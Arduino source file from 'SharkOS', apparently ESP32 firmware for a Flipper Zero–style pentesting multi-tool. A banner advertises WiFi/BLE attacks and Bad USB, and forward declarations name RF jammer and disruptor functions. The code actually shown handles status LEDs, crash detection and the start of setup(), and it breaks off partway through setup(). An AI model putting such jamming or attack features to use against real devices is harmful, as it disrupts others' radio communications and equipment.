#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\main.ino"
/*

    ███████╗██╗  ██╗ █████╗ ██████╗ ██╗  ██╗ ██████╗ ███████╗
    ██╔════╝██║  ██║██╔══██╗██╔══██╗██║ ██╔╝██╔═══██╗██╔════╝
    ███████╗███████║███████║██████╔╝█████╔╝ ██║   ██║███████╗
    ╚════██║██╔══██║██╔══██║██╔══██╗██╔═██╗ ██║   ██║╚════██║
    ███████║██║  ██║██║  ██║██║  ██║██║  ██╗╚██████╔╝███████║
    ╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝ ╚══════╝


              — CREATED BY Jonathan Stoff —

   - SHARKOS IS A FLIPPER ZERO REPLICA 'OPEN SOURCE' -
              
             ......... DEVELOPERS ........
                    {Jonathan Stoff} 
              
              """ MULTI TOOL DEVICE """

              <FOR>

              [*PENTESTERS & EMBED ENGINEERS 
              HOBBYIST , CYBER SECURITY EXPERTS*]

               #-FEATURES:

               1-WIFI ATTACKS
               2-BLE ATTACKS
               3-BAD USB
               4-NFC
               5-INFRARED
               6-SUB-GHZ
               7-GPIO
               8-APPS
               9-SETTINGS
               10-FILES   

    Process =>  - Bluetooth wait for connection and pairing (with timeout to auto-enable pairing mode)
                - Event queue for incoming BLE commands (with validation and pairing checks)
                - Execute commands from the queue, including starting/stopping background tasks (scans) and dispatching to handlers
                  - Wait for data from the commands that gather data and send it back to connected device
                  - Handle ongoing tasks (non-blocking)
                  - Wait for next BLE command for commands that require multiple steps (e.g. pairing, or multi-part commands)
                - Ensure main loop remains responsive and non-blocking, even when handling complex commands or background tasks
                - Max of one active background task (e.g. scan) at a time, with new tasks stopping previous ones

*/

#include "Arduino.h"
#include "globals.h"

#if defined(ARDUINO_ARCH_ESP32)
#include <esp_system.h>
#endif



extern bool paired;
extern bool pairingMode;
extern volatile bool anyConnected;
extern BLECharacteristic pStatusChar;

unsigned long bootMillis;

static bool crashDetected = false;
static bool pairingBlinkOn = false;
static unsigned long pairingBlinkMillis = 0;
static bool diagBlinkOn = false;
static unsigned long diagBlinkMillis = 0;
static bool bootDiagSentThisConn = false;
static unsigned long bleNotifEnabledAtMs = 0;

// Command/LED transient state (persistent `firstCommandReceived` becomes
// true after the first *valid* BLE command is received).
bool firstCommandReceived = false;          // visible via globals.h
static uint8_t cmdLedState = 0;             // 0 = none, 1 = yellow, 2 = red
static unsigned long cmdLedUntilMs = 0;     // transient override expiry (ms)

#include "events.h"
#include "sdr_arbiter.h"
#include "sdr_tx_interlock.h"
#include "tx_power.h"
#include "gov_sig.h"

#line 81 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\main.ino"
static void setStatusLed(uint8_t r, uint8_t g, uint8_t b);
#line 94 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\main.ino"
void setColor(uint8_t r, uint8_t g, uint8_t b);
#line 96 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\main.ino"
static bool wasCrashReset();
#line 106 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\main.ino"
void indicate_command_success();
#line 113 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\main.ino"
void indicate_command_failure();
#line 120 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\main.ino"
static void updateStatusLed();
#line 187 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\main.ino"
void setup();
#line 236 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\main.ino"
static void pollBluetoothCommands();
#line 247 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\main.ino"
static void pollSerialCommands();
#line 263 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\main.ino"
void loop();
#line 13 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\bad-usb-menu.ino"
void handlebadusbmenu();
#line 37 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\ble-emulator.ino"
void ble_emulate_tick();
#line 5 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\ble-scanner.ino"
static String bytesToUpperHex(const uint8_t *buf, size_t len);
#line 19 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\ble-scanner.ino"
static void blescanner_onResult(BLEAdvertisedDevice advertisedDevice);
#line 132 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\ble-scanner.ino"
void blescanner_scan();
#line 18 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\check-sys-devices.ino"
void checksysdevices();
#line 26 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\check-sys-devices.ino"
void bootRadioTest();
#line 90 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\check-sys-devices.ino"
String getRadioStatusJson();
#line 123 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\check-sys-devices.ino"
void i2cScan();
#line 142 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\check-sys-devices.ino"
bool ensureStorageMounted();
#line 150 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\check-sys-devices.ino"
void sdinfo_readStats();
#line 24 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\coax_beacon.ino"
static ELECHOUSE_CC1101& coaxActiveDriver();
#line 28 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\coax_beacon.ino"
static ELECHOUSE_CC1101& coaxIdleDriver();
#line 32 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\coax_beacon.ino"
static void coaxDeassertPeerCS();
#line 38 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\coax_beacon.ino"
static int coaxClampPower(int p);
#line 49 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\coax_beacon.ino"
String coaxBeaconStatusJson();
#line 65 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\coax_beacon.ino"
void coaxBeaconStop();
#line 76 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\coax_beacon.ino"
bool coaxBeaconStart(int radio, float freqMhz, int powerDbm, uint16_t onMs, uint16_t offMs);
#line 121 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\coax_beacon.ino"
void coaxBeaconTick();
#line 136 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\events.ino"
static void events_check_radio_idle_flush();
#line 256 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\events.ino"
void events_init();
#line 262 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\events.ino"
bool events_enqueue_command(const String &cmd);
#line 281 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\events.ino"
void bluetooth_receive_command(const String &cmd);
#line 296 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\events.ino"
static String events_dequeue();
#line 344 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\events.ino"
static void active_scan_task_runner(void *param);
#line 391 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\events.ino"
static void scan_loop_tick();
#line 493 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\events.ino"
static void wifiCaptureRxCb(void *buf, wifi_promiscuous_pkt_type_t pktType);
#line 531 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\events.ino"
static const char * wifiSubtypeName(uint8_t type, uint8_t sub);
#line 1369 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\events.ino"
static void stop_scan_for_key(const String &key);
#line 1404 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\events.ino"
bool events_validate_topic(const String &payload);
#line 1434 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\events.ino"
static void bluetooth_send_response_internal(const String &payload, const String &inReplyTo);
#line 1450 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\events.ino"
void bluetooth_send_response(const String &payload, const String &inReplyTo);
#line 1457 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\events.ino"
void handleBLECommand(const String &jsonCmd);
#line 2993 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\events.ino"
void events_process_one();
#line 13 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\flasher-tool-function.ino"
void flasherloop();
#line 23 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\flasher-tool-function.ino"
void readSDfiles();
#line 29 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\flasher-tool-function.ino"
void flashBinary(String path);
#line 16 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\flipper_ble.ino"
void flipperBleDisconnect();
#line 21 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\flipper_ble.ino"
void flipperBleSend(const char *s);
#line 25 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\flipper_ble.ino"
bool flipperBleConnectNow(int scanSec);
#line 31 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\flipper_ble.ino"
void flipperBleTick();
#line 42 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void drawMenu();
#line 43 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void blescanner_drawMenu();
#line 44 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void blescanner_drawDeviceDetails(const struct blescanner_Device &d);
#line 46 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void hidShowDebug(const String &s);
#line 47 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void drawnosdcard();
#line 50 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void drawBoxMessage(const char *line1, const char *line2, const char *line3);
#line 51 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void formaterDrawProgress(int progress);
#line 52 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void drawHIDKeyboard();
#line 79 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
ModulationType modulationFromString(const String &s);
#line 87 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
String modulationToString(ModulationType m);
#line 107 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
static bool scanModulationContains(const char *value);
#line 135 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void sendRadioSignalOverBle(const RadioSignal &rs);
#line 157 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
static void write_varint(std::vector<uint8_t> &out, uint64_t v);
#line 165 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
static void write_tag(std::vector<uint8_t> &out, uint32_t field, uint8_t wire_type);
#line 169 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
static void write_fixed32(std::vector<uint8_t> &out, float f);
#line 177 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
static void write_bytes_len_prefixed(std::vector<uint8_t> &out, const uint8_t *buf, size_t len);
#line 183 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
bool encode_radio_signal_pb(const RadioSignal &rs, std::vector<uint8_t> &out);
#line 228 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
static bool encode_status_pb(bool is_scanning, int battery_percent, bool cc1101_1_connected, bool cc1101_2_connected, bool lora_connected, bool nfc_connected, bool wifi_connected, bool bluetooth_connected, bool ir_connected, bool serial_connected, std::vector<uint8_t> &out);
#line 260 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void send_protobuf_framed(const std::vector<uint8_t> &payload);
#line 346 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void initTransceivers();
#line 378 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void runWifiBleScanTasks();
#line 591 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void deactivateSD();
#line 594 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void deactivateNRF1();
#line 604 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void deactivateCC1101();
#line 608 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void deactivateLoRa();
#line 614 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void activateSD();
#line 618 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void autoModeCheck();
#line 627 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void bleRebuildServer();
void deviceSetup();
#line 1003 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hardware-utils.ino"
void sendTestSignalViaCC1101();
#line 39 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
static void diagBlinkYellowStep();
#line 47 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
static int cc1101RawToDbm(byte rssi_raw);
#line 53 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
static void setupCc1101Pair(byte mod, float drateKbaud, float freqMhz);
#line 94 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
static void restoreCc1101Defaults();
#line 112 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
bool cc1101TransmitPacket(ELECHOUSE_CC1101 &drv, int gdo0pin, float freqMhz, const String &mod, const uint8_t *buf, int len);
#line 147 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
static bool tryBidirectionalLoopback(ELECHOUSE_CC1101 &txDrv, ELECHOUSE_CC1101 &rxDrv, const char *label, const char *msg, int dwellMs, int &outRssiDbm);
#line 211 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
static bool proveCc1101ScanDetectsSignal(ELECHOUSE_CC1101 &txDrv, ELECHOUSE_CC1101 &rxDrv, const char *label, int &outDeltaDb);
#line 249 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
bool hwDiagTestCc1101();
#line 352 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
bool hwDiagTestBle();
#line 397 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
bool hwDiagTestWifi();
#line 439 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
static void prepareHspiForLora();
#line 450 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
int16_t loraSmartBegin(float freqMhz);
#line 460 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
static uint8_t loraReadStatusByte();
#line 471 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
static uint16_t loraReadDevErrors();
#line 477 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
static void loraClearDevErrors();
#line 483 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
static bool tryLoraTxConfig(float freqMhz, float tcxoV, bool useLdo, bool dio2Sw, int8_t txPwr, int16_t &outBeginSt, uint16_t &outDevErr, uint32_t &outIrq);
#line 540 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
bool hwDiagTestLora();
#line 619 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
bool hwDiagTestNfc();
#line 666 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
bool hwDiagTestIr();
#line 692 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
bool hwDiagTestNrf24();
#line 725 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
bool hwDiagTestAdc();
#line 747 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
String hwDiagBuildJson();
#line 780 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
String hwDiagRunAll(bool isBoot);
#line 812 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\hw_diag.ino"
void hwDiagHandleSerialCommand(const String &rawLine);
#line 26 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\jammer-spec-channel.ino"
void updateRadios();
#line 34 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\jammer-spec-channel.ino"
void jamChannelNow(int channel);
#line 66 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\jammer-spec-channel.ino"
void jammspecchannel();
#line 62 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\jammer_detect.ino"
static int jamRawToDbm(byte raw);
#line 66 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\jammer_detect.ino"
static void jamPrepCc1101Rx(ELECHOUSE_CC1101 &drv);
#line 78 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\jammer_detect.ino"
static int jamReadCc1101BinDbm(ELECHOUSE_CC1101 &drv, float mhz);
#line 89 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\jammer_detect.ino"
static bool jamCheckNfcExternalField();
#line 121 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\jammer_detect.ino"
String jammerDetectScanOnce(int threshDbm, bool recalibrate, bool verifyFullSecond);
#line 27 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\mqtt_wifi.ino"
static void onMqttMessage(char *topic, byte *payload, unsigned int length);
#line 35 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\mqtt_wifi.ino"
static void applyMqttServer();
#line 43 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\mqtt_wifi.ino"
static bool doMqttConnect();
#line 62 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\mqtt_wifi.ino"
void wifiMqttSetup();
#line 88 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\mqtt_wifi.ino"
void wifiMqttLoop();
#line 114 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\mqtt_wifi.ino"
void wifiMqttConfig(const String &ssid, const String &wpwd, const String &mhost, int mport, const String &muser, const String &mpwd);
#line 150 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\mqtt_wifi.ino"
void wifiMqttSuspend();
#line 158 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\mqtt_wifi.ino"
void wifiMqttResume();
#line 166 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\mqtt_wifi.ino"
bool wifiMqttIsConnected();
#line 2 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\nfc-menu.ino"
void nfc_init();
#line 23 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\nrf-jammer.ino"
void jamChannels(const char* label, int startCh, int endCh);
#line 59 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\nrf-jammer.ino"
void handleSelection(int item);
#line 89 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\nrf-jammer.ino"
void nrfdisruptor();
#line 21 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\nrf-scanner.ino"
void nrfscanner();
#line 30 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\nrf-scanner.ino"
void scanAll();
#line 2 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\nrf-tools.ino"
void handlenrftoolsmenu();
#line 24 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\packet-analyzer.ino"
void initSniffer(struct SnifferGraph &g);
#line 41 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\packet-analyzer.ino"
void switchChannel(struct SnifferGraph &g);
#line 47 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\packet-analyzer.ino"
void updateGraphData(struct SnifferGraph &g, uint8_t value);
#line 56 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\packet-analyzer.ino"
void setupSnifferGraph();
#line 61 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\packet-analyzer.ino"
void updateSnifferGraph();
#line 2 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\restart-logic.ino"
void restartesp();
#line 17 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\restart-logic.ino"
void drawConfirmationUI();
#line 42 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\restart-logic.ino"
void drawCancelledMessage();
#line 49 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\restart-logic.ino"
void restartDevice();
#line 2 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\sub-ghz-menu.ino"
void handlesubghzmenu();
#line 63 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\subghz_control.ino"
void cc1101Read();
#line 87 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\subghz_control.ino"
bool cc1101BothConnected();
#line 90 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\subghz_control.ino"
void cc1101ReportConnectionStatus();
#line 102 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\subghz_control.ino"
static CC1101RegDump readCC1101Regs(ELECHOUSE_CC1101 &drv, int gdo0pin);
#line 142 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\subghz_control.ino"
static void printCC1101Regs(const char *label, const CC1101RegDump &d);
#line 159 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\subghz_control.ino"
static void compareCC1101Regs(const CC1101RegDump &a, const CC1101RegDump &b);
#line 182 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\subghz_control.ino"
static bool tryLoopback(const char *msg, int dwell_ms);
#line 225 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\subghz_control.ino"
String performCc1101TestDetailed();
#line 495 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\subghz_control.ino"
bool performCc1101Test();
#line 500 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\subghz_control.ino"
void loraRead();
#line 521 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\subghz_control.ino"
static void applySnifferMod(ELECHOUSE_CC1101 &drv, const char* mod);
#line 530 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\subghz_control.ino"
static int tryReadFifo(ELECHOUSE_CC1101 &drv, uint8_t *buf, int bufLen);
#line 546 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\subghz_control.ino"
static int captureRawPulseTimings(ELECHOUSE_CC1101 &drv, int gdo0pin, int *outTimings, int maxEdges);
#line 576 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\subghz_control.ino"
static void cc1101SnifferSweep(ELECHOUSE_CC1101 &drv, int gdo0pin, RadioModule moduleId, const String &mod, bool allowAuto);
#line 683 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\subghz_control.ino"
void cc1101SnifferRead();
#line 778 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\subghz_control.ino"
void loraSnifferRead();
#line 855 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\subghz_control.ino"
void irSend(const String &payload);
#line 2 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\universal-remotes.ino"
void handlesuniversalremotemenu();
#line 2 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\wifi-menu.ino"
void handlewifimenu();
#line 4 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\wifi-scanning.ino"
void scanningwifi();
#line 34 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\wifi-scanning.ino"
String wifi_encryptionType(wifi_auth_mode_t encryption);
#line 46 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\wifi_control.ino"
void wifiCtrlSetup();
#line 70 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\wifi_control.ino"
void sharkLockTransport(int which);
#line 99 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\wifi_control.ino"
bool wifiCtrlSend(const char *s);
#line 108 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\wifi_control.ino"
void wifiCtrlLoop();
#line 81 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\main.ino"
static void setStatusLed(uint8_t r, uint8_t g, uint8_t b) {
#if defined(ARDUINO_ARCH_ESP32) && defined(RGB_BUILTIN)
  // YD-ESP32-S3 onboard WS2812 on GPIO 48 uses NEO_GRB color order;
  // scale brightness to 25% and swap R<->G so green/yellow/red/blue are true.
  neopixelWrite(RGB_BUILTIN, g / 4, r / 4, b / 4);
#else
  (void)r;
  (void)g;
  (void)b;
#endif
}

// Simple public helper used elsewhere in codebase
void setColor(uint8_t r, uint8_t g, uint8_t b) { setStatusLed(r, g, b); }

static bool wasCrashReset() {
#if defined(ARDUINO_ARCH_ESP32)
  esp_reset_reason_t reason = esp_reset_reason();
  return reason == ESP_RST_PANIC || reason == ESP_RST_WDT || reason == ESP_RST_TASK_WDT || reason == ESP_RST_INT_WDT;
#else
  return false;
#endif
}

// Called by events code to indicate a successful/known command was received.
void indicate_command_success() {
  firstCommandReceived = true;           // persistently show green from now on
  cmdLedState = 1;                       // yellow flash
  cmdLedUntilMs = millis() + 500;       // 500 ms transient
}

// Called by events code to indicate an unknown/invalid command was received.
void indicate_command_failure() {
  // treat failure as a transient red flash; still mark that a command was seen
  firstCommandReceived = true;
  cmdLedState = 2;                       // red flash
  cmdLedUntilMs = millis() + 500;       // 500 ms transient
}

static void updateStatusLed() {
  unsigned long now = millis();

  // Crash always highest priority
  if (crashDetected) {
    setStatusLed(255, 0, 0);
    return;
  }

  // Transient command LED (flashes) override other states while active
  if (cmdLedUntilMs != 0 && now <= cmdLedUntilMs) {
    if (cmdLedState == 1) {         // yellow
      setStatusLed(255, 200, 0);
      return;
    }
    if (cmdLedState == 2) {         // red
      setStatusLed(255, 0, 0);
      return;
    }
  }

  // A WiFi control client connecting counts as "connected" — show steady green,
  // the same indication as a paired BLE (Android) client.
  if (g_wifiClientConnected) {
    g_bootDiagPendingAck = false;
    setStatusLed(0, 128, 0);
    return;
  }

  // Once paired AND connected over BLE, clear boot-diag yellow blink and
  // switch to the normal steady green color.
  if (paired && anyConnected) {
    g_bootDiagPendingAck = false;
    setStatusLed(0, 128, 0);
    return;
  }

  // While waiting to pair/connect after boot diagnostics, flash yellow on the LED
  if (g_bootDiagPendingAck) {
    if ((now - diagBlinkMillis) >= 400) {
      diagBlinkMillis = now;
      diagBlinkOn = !diagBlinkOn;
    }
    setStatusLed(diagBlinkOn ? 255 : 0, diagBlinkOn ? 200 : 0, 0);
    return;
  }

  // After first valid command, show steady green to indicate 'active' state
  if (firstCommandReceived) {
    setStatusLed(0, 128, 0);
    return;
  }

  // Pairing mode (only shown before firstCommandReceived)
  if (pairingMode) {
    if ((now - pairingBlinkMillis) >= 400) {
      pairingBlinkMillis = now;
      pairingBlinkOn = !pairingBlinkOn;
    }
    setStatusLed(0, 0, pairingBlinkOn ? 255 : 0);
    return;
  }

  // Fall back to idle blue
  setStatusLed(0, 0, 255);
}

void setup() {
  Serial.begin(115200);
  Serial.println("SharkOS starting (headless BLE mode)");
  delay(4500);  // Allow USB CDC to enumerate before any heavy init
  Serial.println("SharkOS passed the delay");

  crashDetected = wasCrashReset();
  if (crashDetected) {
    Serial.println("WARNING: Previous boot crashed (WDT/panic detected)");
  }

  // Initialize device (was previously setup) — deviceSetup starts BLE advertising
  deviceSetup();
